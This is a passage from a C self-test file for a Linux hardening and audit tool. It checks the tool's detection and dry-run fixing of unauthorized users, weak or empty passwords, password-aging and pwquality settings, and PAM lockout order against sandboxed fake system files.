/* selftest_m2_cp19.c — M2-D：CP19 §7.3 二十二项静态夹具测试。
 * 每项用 fake root（mkdtemp 沙箱 + CCS_AUDIT_ROOT）与 set_cfg 填好的
 * 期望值，断言映射检查的 scan 判定与 CP19 期望一致。
 * Q1/Q2 映射到 forensics decode / find-media，由 M2-C 实现——本文件只
 * 断言映射表完整（Q1→forensics decode、Q2→forensics find-media），
 * 不直接调其代码；功能覆盖属于 M2-C 的 forensics 自测组。
 * 其余 20 项逐项断言。模式与 tests/selftest_linux3.c 一致。
 * 注意：本文件只用 set_cfg + [profile.effective] 键，不经过
 * profile_load_all，故与模板合入顺序无关；PATH 桩只在用例内 push，
 * 用例结束即 restore；chpasswd/pkill 类 fix 一律 dry-run 断言排队，
 * 永不真实提交。
 */

#include <stdio.h>
#include "selftest.h" /* spath_register/spath_release/spath_free_all */
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>

#include "../src/util.h"
#include "../src/config.h"
#include "../src/core/registry.h"
#include "../src/core/txn.h"
#include "../src/engine/engine.h"
#include "../src/vendor/linux/checks.h"

/* crypt()：Q5 弱密码哈希夹具运行时生成；无此头文件时 Q5 的
 * known_passwords 部分跳过（空密码部分不受影响）。 */
#if defined(__has_include)
#  if __has_include(<crypt.h>)
#    include <crypt.h>
#    define CCS_TEST_HAVE_CRYPT 1
#  endif
#endif

#ifdef __COSMOPOLITAN__
/* cosmocc 4.0.2 libc 无 open_memstream（头文件未声明、链接无符号）：
 * 与 tests/selftest.c 同款垫片：用 fmemopen 固定大缓冲替代——selftest
 * 仅用它捕获 txn 日志文本，fclose 后缓冲即 NUL 结尾字符串，语义足够。 */
static FILE *ccs_open_memstream(char **ptr, size_t *sizeloc)
{
    size_t cap = 1 << 18;
    char *buf = xmalloc(cap);
    memset(buf, 0, cap);
    FILE *f = fmemopen(buf, cap - 1, "w");
    if (!f) { free(buf); return NULL; }
    *ptr = buf;
    if (sizeloc) *sizeloc = cap;
    return f;
}
#define open_memstream ccs_open_memstream
#endif

static int g_pass = 0, g_fail = 0;
static char g_sandbox[PATH_MAX];
static char g_vroot[PATH_MAX];
static FILE *g_devnull = NULL;
static int g_bkseq = 0;
static int g_cfgseq = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

static char *spath(const char *rel) { char *p = str_fmt("%s/%s", g_sandbox, rel); spath_register(p); return p; }
static char *vpath(const char *abs) { return str_fmt("%s%s", g_vroot, abs); }

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_m2_cp19: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}

static void vwfile(const char *abs, const char *content)
{
    char *p = vpath(abs);
    wfile(p, content);
    free(p);
}

static void vmkdir(const char *abs, unsigned mode)
{
    char *p = vpath(abs);
    mkdir_p(p, (mode_t)mode);
    chmod(p, (mode_t)mode);
    free(p);
}

static void vchmod(const char *abs, unsigned mode)
{
    char *p = vpath(abs);
    chmod(p, (mode_t)mode);
    free(p);
}

static char *vread(const char *abs)
{
    char *p = vpath(abs);
    char *c = NULL;
    if (eng_read(p, &c, NULL) != 0) c = NULL;
    free(p);
    return c;
}

static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "cfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) { fprintf(stderr, "selftest_m2_cp19: cfg_load failed\n"); exit(1); }
    spath_release(p);
}

static const struct check_item *find_item(const char *id)
{
    int n = 0;
    const struct check_item *all = registry_platform_all("linux", &n);
    for (int i = 0; i < n; i++)
        if (strcmp(all[i].id, id) == 0) return &all[i];
    return NULL;
}

static int scan_status(const struct check_item *it)
{
    struct findings f = {0};
    it->scan(&f);
    int s = findings_status(&f);
    findings_free(&f);
    return s;
}

static int scan_has(const struct check_item *it, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}

static int scan_has_status(const struct check_item *it, int status, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == status && strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}

static int scan_has_fail(const struct check_item *it)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == F_FAIL) found = 1;
    findings_free(&f);
    return found;
}

static struct txn *mk_txn3(const char *item, int dry, struct txn_round **round_out)
{
    char bkname[64];
    snprintf(bkname, sizeof(bkname), "bk%d", g_bkseq++);
    char *bd = spath(bkname);
    struct txn_round *r = txn_round_begin(bd, g_devnull);
    spath_release(bd);
    struct txn *t = txn_new(r, item, dry);
    if (round_out) *round_out = r;
    return t;
}

/* dry-run fix + memstream 日志捕获：调用方在 end 后 fclose(*ms_out) 再读 capbuf */
static struct txn *mk_txn_log(const char *item, int dry, char **capbuf, size_t *caplen,
                              FILE **ms_out, struct txn_round **round_out)
{
    char bkname[64];
    snprintf(bkname, sizeof(bkname), "bklog%d", g_bkseq++);
    char *bd = spath(bkname);
    FILE *ms = open_memstream(capbuf, caplen);
    struct txn_round *r = txn_round_begin(bd, ms);
    spath_release(bd);
    struct txn *t = txn_new(r, item, dry);
    if (ms_out) *ms_out = ms;
    if (round_out) *round_out = r;
    return t;
}

static void real_fix_ok(const struct check_item *it)
{
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 0, &rd);
    CHECK(t != NULL);
    if (!t) { txn_round_end(rd); return; }
    CHECK(it->fix(t) == 0);
    CHECK(txn_commit(t) == 0);
    txn_free(t);
    txn_round_end(rd);
}

static int fix_returns(const struct check_item *it, int want)
{
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    int rc = t ? it->fix(t) : -99;
    if (t) txn_free(t);
    txn_round_end(rd);
    return rc == want;
}

static void write_script(const char *path, const char *content)
{
    wfile(path, content);
    chmod(path, 0755);
}

/* PATH 前插 stub 目录，返回旧 PATH（调用方 restore 后 free） */
static char *m2_path_push(const char *dir)
{
    const char *old = getenv("PATH");
    char *saved = old ? xstrdup(old) : xstrdup("");
    char *np = str_fmt("%s:%s", dir, saved);
    setenv("PATH", np, 1);
    free(np);
    return saved;
}

static void m2_path_restore(char *saved)
{
    setenv("PATH", saved ? saved : "", 1);
    free(saved);
}

/* 状态化 systemctl 桩（与 tests/selftest.c 的 write_stateful_systemctl 同款：
 * is-enabled/is-active 按 marker 文件判定；disable/mask/stop 落 marker） */
static void write_stateful_systemctl(const char *stub)
{
    struct sbuf sb;
    sb_init(&sb);
    sb_add(&sb, "#!/bin/sh\nd=\"");
    sb_add(&sb, stub);
    sb_add(&sb, "/svcstate\"\nmkdir -p \"$d\"\nop=\"$1\"\n"
                "if [ \"$op\" = \"list-unit-files\" ]; then\n"
                "  while read -r line; do\n"
                "    u=$(printf '%s' \"$line\" | cut -d' ' -f1)\n"
                "    [ -f \"$d/$u.disabled\" ] && continue\n"
                "    printf '%s\\n' \"$line\"\n"
                "  done < \"");
    sb_add(&sb, stub);
    sb_add(&sb, "/unitfiles.txt\"\n  exit 0\nfi\nunit=\"$3\"\n"
                "case \"$op\" in\n"
                "  is-enabled) [ -f \"$d/$unit.disabled\" ] && exit 1; exit 0 ;;\n"
                "  is-active) [ -f \"$d/$unit.stopped\" ] && exit 3; exit 0 ;;\n"
                "  disable|mask) : > \"$d/$unit.disabled\"; exit 0 ;;\n"
                "  stop) : > \"$d/$unit.stopped\"; exit 0 ;;\n"
                "  *) exit 0 ;;esac\n");
    char *p = str_fmt("%s/systemctl", stub);
    write_script(p, sb.buf);
    free(p);
    sb_free(&sb);
}

/* ---- 共享账户夹具 ---- */
static const char *PASSWD_CP19 =
    "root:x:0:0:root:/root:/bin/bash\n"
    "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
    "bob:x:1001:1001:Bob:/home/bob:/bin/bash\n"
    "mallory:x:1002:1002:M:/home/mallory:/bin/bash\n"
    "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n";
static const char *GROUP_CP19 =
    "root:x:0:\n"
    "daemon:x:1:\n"
    "sudo:x:27:alice\n"
    "adm:x:4:\n"
    "shadow:x:42:\n"
    "docker:x:999:\n"
    "alice:x:1000:\n"
    "bob:x:1001:\n"
    "mallory:x:1002:\n";
static const char *SHADOW_CP19 =
    "root:*:19000:0:99999:7:::\n"
    "alice:$6$xyzabc:19000:0:99999:7:::\n"
    "bob:$1$md5salt$md5hashvalue:19000:0:99999:7:::\n";

static void write_accounts(void)
{
    vwfile("/etc/passwd", PASSWD_CP19);
    vwfile("/etc/group", GROUP_CP19);
    vwfile("/etc/shadow", SHADOW_CP19);
}

static void setup_vroot(void)
{
    char *vr = spath("vroot");
    snprintf(g_vroot, sizeof(g_vroot), "%s", vr);
    spath_release(vr);
    mkdir_p(g_vroot, 0755);
    write_accounts();
    vwfile("/etc/login.defs", "PASS_MAX_DAYS 90\nPASS_MIN_DAYS 7\nPASS_WARN_AGE 7\n");
    vmkdir("/home/alice", 0755);
    vmkdir("/home/bob", 0755);
    vmkdir("/home/mallory", 0755);
    setenv("CCS_AUDIT_ROOT", g_vroot, 1);
    unsetenv("CCS_AUDIT_OUT_DIR");
    unsetenv("CCS_TEST_LISTENING_PORTS_FIXTURE");
    /* 基线配置：把各测试依赖的键显式置为中性值（cfg 为进程级状态，
     * 主 selftest 的残留键不可依赖；各用例再按需覆写） */
    set_cfg("[core]\n"
            "destructive = false\n"
            "quarantine_enabled = true\n"
            "service_allowlist_mode = false\n"
            "[linux.accounts]\n"
            "expected_users =\n"
            "expected_admins =\n"
            "known_passwords =\n"
            "std_sys_users =\n"
            "[linux.password]\n"
            "default_new_password =\n"
            "weak_password_mode =\n"
            "[linux.services]\n"
            "deny_services =\n"
            "[linux.network]\n"
            "expected_listen_ports =\n"
            "[linux.files]\n"
            "media_scan_dirs =\n"
            "[linux.updates]\n"
            "update_check = true\n"
            "[scenario]\n"
            "required_services =\n"
            "required_software =\n"
            "[profile.effective]\n"
            "checks.passwd_policy.expected_values.PASS_MIN_DAYS =\n"
            "checks.passwd_policy.expected_values.minlen =\n"
            "checks.pwquality_config.expected_values.minlen =\n"
            "checks.pam_lockout.expected_values.faillock_preauth =\n"
            "checks.pam_lockout.expected_values.faillock_authfail =\n"
            "checks.pam_lockout.expected_values.faillock_authsucc =\n"
            "checks.pam_unix_hardening.expected_values.nullok =\n"
            "checks.sysctl.expected_values.net.ipv4.tcp_syncookies =\n"
            "checks.sysctl.expected_values.net.ipv4.ip_forward =\n"
            "checks.unattended_upgrades.expected_values.Update-Package-Lists =\n"
            "checks.unattended_upgrades.expected_values.Unattended-Upgrade =\n"
            "checks.permissions.expected_values./etc/shadow =\n"
            "checks.svc_config.expected_values.PermitRootLogin =\n");
}

/* ================= Q1/Q2 映射（forensics，M2-C 实现） ================= */
static void test_cp19_q01_q02_mapping(void)
{
    /* 映射表完整性：Q1→forensics decode、Q2→forensics find-media；
     * 其余 20 项各有检查 id（Q18 两项：apt_sources + updates）。
     * 功能覆盖属于 M2-C 的 forensics 自测组，本文件不断言其代码。 */
    static const struct { int q; const char *target; } map[] = {
        {1, "forensics decode"}, {2, "forensics find-media"},
        {3, "users"}, {4, "admins"}, {5, "passwd_policy"}, {6, "group_members"},
        {7, "passwd_policy"}, {8, "pwquality_config"}, {9, "pam_lockout"},
        {10, "pam_unix_hardening"}, {11, "sysctl"}, {12, "sysctl"},
        {13, "firewall"}, {14, "permissions"}, {15, "services_deny"},
        {16, "services_deny"}, {17, "unattended_upgrades"}, {18, "apt_sources"},
        {18, "updates"}, {19, "media_files"}, {20, "prohibited_software"},
        {21, "persistence_cron"}, {22, "svc_config"},
    };
    int nmap = (int)(sizeof(map) / sizeof(map[0]));
    CHECK(nmap == 23); /* Q18 占两行 */
    int seen[23] = {0};
    for (int i = 0; i < nmap; i++) {
        if (map[i].q >= 1 && map[i].q <= 22) seen[map[i].q] = 1;
    }
    for (int q = 1; q <= 22; q++) CHECK(seen[q]);
    CHECK(strcmp(map[0].target, "forensics decode") == 0);
    CHECK(strcmp(map[1].target, "forensics find-media") == 0);
    /* 其余目标均须是已注册的检查 id（forensics 两行除外） */
    for (int i = 2; i < nmap; i++) CHECK(find_item(map[i].target) != NULL);
}

/* ================= Q3 users ================= */
static void test_cp19_q03_users(void)
{
    const struct check_item *it = find_item("users");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[scenario]\nauthorized_users = alice bob\n"); /* deep27 B-P1-1 scenario 口径 */
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
           "bob:x:1001:1001:Bob:/home/bob:/bin/bash\n"
           "athorne:x:1003:1003:A:/home/athorne:/bin/bash\n"
           "pbaelish:x:1004:1004:P:/home/pbaelish:/bin/bash\n"
           "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n");
    CHECK(scan_has_status(it, F_FAIL, "基线外普通用户：athorne"));
    CHECK(scan_has_status(it, F_FAIL, "基线外普通用户：pbaelish"));
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
           "bob:x:1001:1001:Bob:/home/bob:/bin/bash\n"
           "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n");
    CHECK(scan_status(it) == F_PASS);
    write_accounts();
    set_cfg("[scenario]\nauthorized_users =\n");
}

/* ================= Q4 admins ================= */
static void test_cp19_q04_admins(void)
{
    const struct check_item *it = find_item("admins");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[scenario]\nadmins = alice\n");
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
           "jlannister:x:1003:1003:J:/home/jlannister:/bin/bash\n"
           "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n");
    vwfile("/etc/group",
           "root:x:0:\ndaemon:x:1:\nsudo:x:27:alice,jlannister\nadm:x:4:\n"
           "shadow:x:42:\ndocker:x:999:\nalice:x:1000:\njlannister:x:1003:\n");
    CHECK(scan_has_status(it, F_FAIL, "sudo 组存在基线外管理员"));
    CHECK(scan_has(it, "jlannister"));
    vwfile("/etc/group",
           "root:x:0:\ndaemon:x:1:\nsudo:x:27:alice\nadm:x:4:\n"
           "shadow:x:42:\ndocker:x:999:\nalice:x:1000:\njlannister:x:1003:\n");
    CHECK(scan_status(it) == F_PASS);
    write_accounts();
    set_cfg("[scenario]\nadmins =\n");
}

/* ================= Q5 passwd_policy 弱密码 ================= */
static void test_cp19_q05_weak_passwords(void)
{
    const struct check_item *it = find_item("passwd_policy");
    CHECK(it != NULL);
    if (!it) return;
    /* login.defs / pwquality 基线合规，只留弱密码用户作变量 */
    vwfile("/etc/login.defs", "PASS_MAX_DAYS 90\nPASS_MIN_DAYS 7\nPASS_WARN_AGE 7\n");
    vwfile("/etc/security/pwquality.conf", "minlen = 14\n");
    set_cfg("[profile.effective]\n"
            "checks.passwd_policy.expected_values.PASS_MIN_DAYS = 7\n"
            "checks.passwd_policy.expected_values.minlen = 14\n"
            "checks.pwquality_config.expected_values.minlen = 14\n"
            "[linux.accounts]\n"
            "known_passwords = weakpass9\n");
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "weakling:x:1001:1001:Weak:/home/weakling:/bin/bash\n"
           "stronguser:x:1002:1002:Strong:/home/stronguser:/bin/bash\n"
           "ghost:x:1003:1003:G:/home/ghost:/bin/bash\n");
#ifdef CCS_TEST_HAVE_CRYPT
    char *h1 = xstrdup(crypt("weakpass9", "$6$ccskp$"));
    char *h2 = xstrdup(crypt("Xq9!uniqueZz", "$6$ccskp$"));
    CHECK(h1[0] == '$' && h2[0] == '$');
    char *sh = str_fmt("root:*:19000:0:99999:7:::\n"
                       "weakling:%s:19000:0:99999:7:::\n"
                       "stronguser:%s:19000:0:99999:7:::\n"
                       "ghost::19000:0:99999:7:::\n", h1, h2);
#else
    char *sh = xstrdup("root:*:19000:0:99999:7:::\n"
                       "weakling:$6$ccskp$dummyhashvalue:19000:0:99999:7:::\n"
                       "stronguser:$6$ccskp$otherhashvalue:19000:0:99999:7:::\n"
                       "ghost::19000:0:99999:7:::\n");
#endif
    vwfile("/etc/shadow", sh);
    free(sh);
#ifdef CCS_TEST_HAVE_CRYPT
    CHECK(scan_has_status(it, F_FAIL, "账户 weakling 的口令命中 known_passwords"));
    CHECK(!scan_has(it, "stronguser"));
#endif
    CHECK(scan_has_status(it, F_FAIL, "空密码账户 ghost"));
    /* fix 默认：不自动写统一密码，不排队任何 chpasswd */
    {
        struct txn_round *rd = NULL;
        char *capbuf = NULL; size_t caplen = 0;
        FILE *ms = NULL;
        struct txn *t = mk_txn_log(it->id, 1, &capbuf, &caplen, &ms, &rd);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 0);
            CHECK(txn_commit(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
        fclose(ms);
        CHECK(capbuf && !strstr(capbuf, "chpasswd"));
        free(capbuf);
    }
    /* fix 显式配置：生成每用户唯一强口令并本地安全记录 */
    {
        char *outdir = spath("out");
        char *cfgtext = str_fmt("[linux.password]\nweak_password_mode = generate-unique\n"
                                "[core]\noutput_dir = %s\n", outdir);
        set_cfg(cfgtext);
        free(cfgtext);
        struct txn_round *rd = NULL;
        char *capbuf = NULL; size_t caplen = 0;
        FILE *ms = NULL;
        struct txn *t = mk_txn_log(it->id, 1, &capbuf, &caplen, &ms, &rd);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 0);
            CHECK(txn_commit(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
        fclose(ms);
        CHECK(capbuf && strstr(capbuf, "chpasswd"));
        CHECK(capbuf && strstr(capbuf, "FS_WRITE"));
        CHECK(capbuf && strstr(capbuf, "weak-password-resets-"));
        /* 记录写不跟随符号链接、0600 直接落盘（审查 P1）：不再有
         * 先 0644 落盘再 chmod 的步骤。 */
        CHECK(capbuf && strstr(capbuf, "不跟随符号链接"));
        CHECK(capbuf && strstr(capbuf, "模式 0600"));
        CHECK(capbuf && !strstr(capbuf, "chmod")); /* 无单独 chmod 步骤 */
        free(capbuf);
        spath_release(outdir);
    }
    /* 清理：恢复基线账户与配置，避免污染后续用例 */
    write_accounts();
    set_cfg("[linux.accounts]\nknown_passwords =\n"
            "[linux.password]\ndefault_new_password =\nweak_password_mode =\n"
            "[core]\noutput_dir =\n");
#ifdef CCS_TEST_HAVE_CRYPT
    free(h1); free(h2);
#endif
}

/* ================= Q6 group_members ================= */
static void test_cp19_q06_group_members(void)
{
    const struct check_item *it = find_item("group_members");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[scenario]\nrequired_group_members = bselmy:queensguard\n");
    vwfile("/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "bselmy:x:1003:1003:B:/home/bselmy:/bin/bash\n"
           "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n");
    vwfile("/etc/group",
           "root:x:0:\nqueensguard:x:2000:\nbselmy:x:1003:\n");
    CHECK(scan_has_status(it, F_FAIL, "关键组成员缺失：bselmy 应属于 queensguard 组"));
    vwfile("/etc/group",
           "root:x:0:\nqueensguard:x:2000:bselmy\nbselmy:x:1003:\n");
    CHECK(scan_status(it) == F_PASS);
    write_accounts();
    set_cfg("[scenario]\nrequired_group_members =\n");
}

/* ================= Q7 passwd_policy PASS_MIN_DAYS ================= */
static void test_cp19_q07_pass_min_days(void)
{
    const struct check_item *it = find_item("passwd_policy");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[profile.effective]\n"
            "checks.passwd_policy.expected_values.PASS_MIN_DAYS = 7\n"
            "checks.passwd_policy.expected_values.minlen = 12\n"
            "checks.pwquality_config.expected_values.minlen = 12\n"
            "[linux.accounts]\nknown_passwords =\n");
    vwfile("/etc/security/pwquality.conf", "minlen = 12\n");
    /* 注释掉的正确值不得欺骗判定：数据行 0 → FAIL */
    vwfile("/etc/login.defs", "#PASS_MIN_DAYS 7\nPASS_MIN_DAYS 0\nPASS_MAX_DAYS 90\nPASS_WARN_AGE 7\n");
    CHECK(scan_has_status(it, F_FAIL, "PASS_MIN_DAYS=0"));
    /* 重复定义：末行生效——0→7 判 PASS（冲突另有 WARN，不判 FAIL） */
    vwfile("/etc/login.defs", "PASS_MIN_DAYS 0\nPASS_MIN_DAYS 7\nPASS_MAX_DAYS 90\nPASS_WARN_AGE 7\n");
    CHECK(!scan_has_fail(it));
    CHECK(scan_has_status(it, F_PASS, "PASS_MIN_DAYS=7 符合目标"));
    /* 重复定义：末行生效——7→0 判 FAIL */
    vwfile("/etc/login.defs", "PASS_MIN_DAYS 7\nPASS_MIN_DAYS 0\nPASS_MAX_DAYS 90\nPASS_WARN_AGE 7\n");
    CHECK(scan_has_status(it, F_FAIL, "PASS_MIN_DAYS=0"));
    /* 精确等于才 PASS（审查 E 变异缺口）：>7 与 0<值<7 都须 FAIL，否则
     * 把 != 改成 >= / <= 的变异测不出来。 */
    vwfile("/etc/login.defs", "PASS_MIN_DAYS 14\nPASS_MAX_DAYS 90\nPASS_WARN_AGE 7\n");
    CHECK(scan_has_status(it, F_FAIL, "PASS_MIN_DAYS=14（目标精确为 7）"));
    vwfile("/etc/login.defs", "PASS_MIN_DAYS 1\nPASS_MAX_DAYS 90\nPASS_WARN_AGE 7\n");
    CHECK(scan_has_status(it, F_FAIL, "PASS_MIN_DAYS=1（目标精确为 7）"));
    /* 完整 fix 周期：FAIL → fix+commit → PASS */
    vwfile("/etc/login.defs", "PASS_MIN_DAYS 0\nPASS_MAX_DAYS 90\nPASS_WARN_AGE 7\n");
    CHECK(scan_has_fail(it));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    char *c = vread("/etc/login.defs");
    CHECK(c && strstr(c, "PASS_MIN_DAYS 7") && !strstr(c, "\nPASS_MIN_DAYS 0"));
    free(c);
    vwfile("/etc/login.defs", "PASS_MAX_DAYS 90\nPASS_MIN_DAYS 7\nPASS_WARN_AGE 7\n");
    /* minlen 末行生效（审查 P1，E 变异缺口）：pwquality.conf 重复定义时
     * 以后行覆盖为准，首匹配会把“先强后弱”误判为强。先把
     * common-password 定为无 token 的 pwquality 行，使 conf 为唯一
     * 来源（deep11 E-P2-3 跨模块 max 语义下，遗留的强 token 会
     * 掩盖 conf 弱值——那是正确语义，不是 conf 判定失效）。 */
    vwfile("/etc/pam.d/common-password",
           "password requisite pam_pwquality.so retry=3\n");
    vwfile("/etc/security/pwquality.conf", "minlen = 8\nminlen = 12\n");
    CHECK(scan_has_status(it, F_PASS, "pwquality minlen=12"));
    vwfile("/etc/security/pwquality.conf", "minlen = 12\nminlen = 8\n");
    CHECK(scan_has_status(it, F_FAIL, "pwquality minlen=8"));
    /* fix 收敛：先注释全部旧行再写，末行旧值不复活 */
    real_fix_ok(it);
    CHECK(scan_has_status(it, F_PASS, "pwquality minlen=12"));
    c = vread("/etc/security/pwquality.conf");
    CHECK(c && strstr(c, "minlen = 12") && !strstr(c, "\nminlen = 8"));
    free(c);
    /* common-password 回退：pwquality.conf 无 minlen 时取 pam 行末行；
     * 注释行不计。 */
    vwfile("/etc/security/pwquality.conf", "dcredit = -1\n");
    vwfile("/etc/pam.d/common-password",
           "password requisite pam_pwquality.so retry=3 minlen=8\n"
           "password requisite pam_pwquality.so minlen=12\n");
    CHECK(scan_has_status(it, F_PASS, "pwquality minlen=12"));
    /* deep11 E-P2-3：重复模块行各自校验、生效值取 max——
     * 12+8 的生效下限是 12（旧 last-wins 报 8 假 FAIL）。
     * 弱值面用 8+9 验证 max=9 仍 FAIL，注释行不计。 */
    vwfile("/etc/pam.d/common-password",
           "# password requisite pam_pwquality.so minlen=14\n"
           "password requisite pam_pwquality.so minlen=12\n"
           "password requisite pam_pwquality.so minlen=8\n");
    CHECK(scan_has_status(it, F_PASS, "pwquality minlen=12"));
    vwfile("/etc/pam.d/common-password",
           "# password requisite pam_pwquality.so minlen=14\n"
           "password requisite pam_pwquality.so minlen=8\n"
           "password requisite pam_pwquality.so minlen=9\n");
    CHECK(scan_has_status(it, F_FAIL, "pwquality minlen=9"));
    set_cfg("[profile.effective]\n"
            "checks.passwd_policy.expected_values.PASS_MIN_DAYS =\n"
            "checks.passwd_policy.expected_values.minlen =\n"
            "checks.pwquality_config.expected_values.minlen =\n");
}

/* ================= Q8 pwquality_config ================= */
static void test_cp19_q08_pwquality(void)
{
    const struct check_item *it = find_item("pwquality_config");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[profile.effective]\nchecks.pwquality_config.expected_values.minlen = 12\n");
    /* deep10 A-P1-3：minlen 生效值 PAM token 优先，Q7 遗留的
     * common-password minlen=8 须重置，否则 conf=12 也判 FAIL */
    vwfile("/etc/pam.d/common-password",
           "password requisite pam_pwquality.so retry=3\n");
    vwfile("/etc/security/pwquality.conf",
           "minlen = 12\ndcredit = -1\nucredit = -1\nlcredit = -1\nocredit = -1\nmaxrepeat = 3\ndifok = 2\nmaxsequence = 4\ndictcheck = 1\nenforce_for_root\n");
    CHECK(scan_status(it) == F_PASS);
    vwfile("/etc/security/pwquality.conf",
           "minlen = 8\ndcredit = -1\nucredit = -1\nlcredit = -1\nocredit = -1\nmaxrepeat = 3\ndifok = 2\nmaxsequence = 4\ndictcheck = 1\nenforce_for_root\n");
    CHECK(scan_has_status(it, F_FAIL, "pwquality minlen=8 不符合目标 12"));
    /* 完整 fix 周期：FAIL → fix+commit → PASS */
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    char *c = vread("/etc/security/pwquality.conf");
    CHECK(c && strstr(c, "minlen = 12") && !strstr(c, "\nminlen = 8"));
    free(c);
    /* fix 永不下调：minlen=16 已强于期望 12，fix 不排队任何写入 */
    vwfile("/etc/security/pwquality.conf",
           "minlen = 16\ndcredit = -1\nucredit = -1\nlcredit = -1\nocredit = -1\nmaxrepeat = 3\ndifok = 2\nmaxsequence = 4\ndictcheck = 1\nenforce_for_root\n");
    CHECK(scan_status(it) == F_PASS);
    {
        struct txn_round *rd = NULL;
        struct txn *t = mk_txn3(it->id, 1, &rd);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 2); /* 无动作计跳过（deep12 C-P2-5 口径） */
            CHECK(txn_action_count(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
    }
    set_cfg("[profile.effective]\nchecks.pwquality_config.expected_values.minlen =\n");
}

/* ================= Q9 pam_lockout ================= */
static void test_cp19_q09_pam_lockout(void)
{
    const struct check_item *it = find_item("pam_lockout");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[profile.effective]\n"
            "checks.pam_lockout.expected_values.faillock_preauth = auth required pam_faillock.so preauth silent deny=5 unlock_time=900\n"
            "checks.pam_lockout.expected_values.faillock_authfail = auth [default=die] pam_faillock.so authfail deny=5 unlock_time=900\n"
            "checks.pam_lockout.expected_values.faillock_authsucc = auth sufficient pam_faillock.so authsucc\n");
    /* 三行齐全（含多余空白归一化后相等）→ PASS */
    vwfile("/etc/pam.d/common-auth",
           "auth required pam_env.so\n"
           "auth  required  pam_faillock.so preauth silent deny=5 unlock_time=900\n"
           "auth [success=1 default=ignore] pam_unix.so nullok\n"
           "auth [default=die] pam_faillock.so authfail deny=5 unlock_time=900\n"
           "auth sufficient pam_faillock.so authsucc\n"
           "auth requisite pam_deny.so\n");
    vwfile("/etc/pam.d/common-account", "account required pam_faillock.so\naccount required pam_unix.so\n");
    CHECK(scan_status(it) == F_PASS);
    /* 缺一行 → FAIL，指名缺失的 EV 键 */
    vwfile("/etc/pam.d/common-auth",
           "auth required pam_env.so\n"
           "auth required pam_faillock.so preauth silent deny=5 unlock_time=900\n"
           "auth [success=1 default=ignore] pam_unix.so nullok\n"
           "auth [default=die] pam_faillock.so authfail deny=5 unlock_time=900\n"
           "auth requisite pam_deny.so\n");
    CHECK(scan_has_status(it, F_FAIL, "缺失期望行 faillock_authsucc"));
    /* 三行齐全但顺序错 → FAIL（审查 P1：PAM 顺序敏感，preauth 须在
     * pam_unix 前、authsucc 须在 authfail 后；只判存在会漏报）。 */
    vwfile("/etc/pam.d/common-auth",
           "auth required pam_env.so\n"
           "auth [success=1 default=ignore] pam_unix.so nullok\n"
           "auth required pam_faillock.so preauth silent deny=5 unlock_time=900\n"
           "auth [default=die] pam_faillock.so authfail deny=5 unlock_time=900\n"
           "auth sufficient pam_faillock.so authsucc\n"
           "auth requisite pam_deny.so\n");
    CHECK(scan_has_status(it, F_FAIL, "顺序错误"));
    CHECK(scan_status(it) != F_PASS);
    vwfile("/etc/pam.d/common-auth",
           "auth required pam_env.so\n"
           "auth required pam_faillock.so preauth silent deny=5 unlock_time=900\n"
           "auth [success=1 default=ignore] pam_unix.so nullok\n"
           "auth sufficient pam_faillock.so authsucc\n"
           "auth [default=die] pam_faillock.so authfail deny=5 unlock_time=900\n"
           "auth requisite pam_deny.so\n");
